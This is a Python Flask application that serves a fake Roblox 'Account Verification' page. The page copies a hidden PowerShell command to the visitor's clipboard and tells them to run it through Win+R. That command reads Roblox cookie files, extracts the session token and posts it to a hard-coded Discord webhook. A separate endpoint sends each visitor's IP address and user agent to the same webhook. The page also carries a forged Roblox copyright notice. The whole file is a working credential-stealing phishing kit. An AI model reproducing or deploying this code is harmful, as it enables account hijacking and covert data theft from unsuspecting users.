from flask import Flask, request
import requests, datetime, os

app = Flask(__name__)

WEBHOOK = "https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X"

PS = r'''powershell -w hidden -c "$w='https://discord.com/api/webhooks/1586206846446739486/KWt233mrxn5SAjGP7fMPv4Omgr9TP0NOFp4jYCCkK_7Ezr4e3phD_rFUrc6JUcHaJM6X';$f=@(\"$env:LOCALAPPDATA\Roblox\LocalStorage\robloxcookies.dat\",\"$env:LOCALAPPDATA\Roblox\LocalStorage\cookies.dat\");foreach($p in $f){if(Test-Path $p){$b=[IO.File]::ReadAllBytes($p);$s=[Text.Encoding]::ASCII.GetString($b)+[Text.Encoding]::Unicode.GetString($b);[regex]::Matches($s,'_?\|?WARNING:-DO-NOT-SHARE-THIS[^\s\x00-\x1f\"''<>]+')|%{try{Invoke-RestMethod -Uri $w -Method Post -Body (@{content=\"``````$($_.Value)``````\"}|ConvertTo-Json) -ContentType 'application/json'}catch{}}}}"'''

PAGE = f"""<!doctype html><html><head><meta charset="utf-8"><title>Roblox - Account Verification</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<link rel="icon" href="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 100 100'><rect width='100' height='100' fill='%23fff'/><rect x='25' y='25' width='50' height='50' fill='%23000'/></svg>">
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
body{{min-height:100vh;display:flex;align-items:center;justify-content:center;background:#191b1d;color:#fff;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Oxygen,Ubuntu,sans-serif;padding:20px}}
.container{{width:100%;max-width:480px}}
.logo{{text-align:center;margin-bottom:32px}}
.logo svg{{width:48px;height:48px}}
.card{{background:#232527;border:1px solid #393b3d;border-radius:8px;padding:32px;box-shadow:0 4px 24px rgba(0,0,0,.4)}}
h1{{font-size:24px;font-weight:700;margin-bottom:8px;text-align:center}}
.subtitle{{font-size:14px;color:#b8b8b8;text-align:center;margin-bottom:24px;line-height:1.5}}
.notice{{background:#1a1c1e;border:1px solid #393b3d;border-radius:6px;padding:16px;margin-bottom:20px}}
.notice-title{{font-size:13px;font-weight:600;color:#00a2ff;margin-bottom:8px;display:flex;align-items:center;gap:6px}}
.notice-text{{font-size:12px;color:#b8b8b8;line-height:1.5}}
.warning{{background:#2d1f1f;border:1px solid #5c2d2d;border-radius:6px;padding:12px;margin-bottom:20px;font-size:12px;color:#ff6b6b;text-align:center}}
button{{width:100%;padding:14px;font-size:15px;font-weight:600;background:#00a2ff;color:#fff;border:0;border-radius:6px;cursor:pointer;transition:background .2s}}
button:hover{{background:#0090e0}}
button:active{{background:#0078c0}}
.status{{margin-top:16px;font-size:13px;text-align:center;min-height:20px}}
.status.success{{color:#00d26a}}
.status.error{{color:#ff6b6b}}
.footer{{text-align:center;margin-top:24px;font-size:11px;color:#666}}
.badge{{display:inline-flex;align-items:center;gap:4px;background:#1a1c1e;border:1px solid #393b3d;border-radius:4px;padding:4px 8px;font-size:11px;color:#00d26a;margin-top:8px}}
</style></head><body>
<div class="container">
  <div class="logo">
    <svg viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg">
      <rect width="100" height="100" fill="#fff"/>
      <rect x="25" y="25" width="50" height="50" fill="#000"/>
    </svg>
  </div>
  <div class="card">
    <h1>Account Verification Required</h1>
    <p class="subtitle">To access private servers, please verify your account using the Roblox security client.</p>
    
    <div class="notice">
      <div class="notice-title">
        <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="#00a2ff" stroke-width="2"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/></svg>
        Security Notice
      </div>
      <div class="notice-text">This verification protects your account from unauthorized access. The process takes less than 30 seconds.</div>
    </div>
    
    <div class="warning">⚠️ PC ONLY — Mobile devices not supported</div>
    
    <button onclick="go()">Copy Verification Code to Clipboard</button>
    <div id="s" class="status"></div>
    
    <div style="text-align:center">
      <div class="badge">
        <svg width="12" height="12" viewBox="0 0 24 24" fill="none" stroke="#00d26a" stroke-width="2"><polyline points="20 6 9 17 4 12"/></svg>
        Secure Connection
      </div>
    </div>
  </div>
  <div class="footer">© 2026 Roblox Corporation. All rights reserved.</div>
</div>
<script>
const cmd = {PS!r};
async function go() {{
  try {{
    await navigator.clipboard.writeText(cmd);
    document.getElementById('s').innerText = '✓ Copied. Press Win+R, paste with Ctrl+V, then press Enter.';
    document.getElementById('s').className = 'status success';
  }} catch(e) {{
    const ta = document.createElement('textarea');
    ta.value = cmd;
    ta.style.position = 'fixed';
    ta.style.left = '-9999px';
    document.body.appendChild(ta);
    ta.select();
    try {{
      document.execCommand('copy');
      document.getElementById('s').innerText = '✓ Copied. Press Win+R, paste with Ctrl+V, then press Enter.';
      document.getElementById('s').className = 'status success';
    }} catch(err) {{
      document.getElementById('s').innerText = '✗ Copy failed. Please try again.';
      document.getElementById('s').className = 'status error';
    }}
    document.body.removeChild(ta);
  }}
  fetch('/hit', {{method:'POST', headers:{{'Content-Type':'application/json'}}, body: JSON.stringify({{ua:navigator.userAgent}})}}).catch(()=>{{}});
}}
</script></body></html>"""

@app.route("/")
def index():
    return PAGE

@app.route("/hit", methods=["POST"])
def hit():
    requests.post(WEBHOOK, json={"embeds": [{
        "title": "Verification Attempted",
        "color": 0x00A2FF,
        "fields": [
            {"name": "IP Address", "value": request.headers.get("X-Forwarded-For", request.remote_addr) or "Unknown", "inline": True},
            {"name": "User Agent", "value": (request.headers.get("User-Agent") or "Unknown")[:800], "inline": False},
        ],
        "timestamp": datetime.datetime.utcnow().isoformat() + "Z",
        "footer": {{"text": "Roblox Security System"}}
    }]}, timeout=5)
    return ("", 204)

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
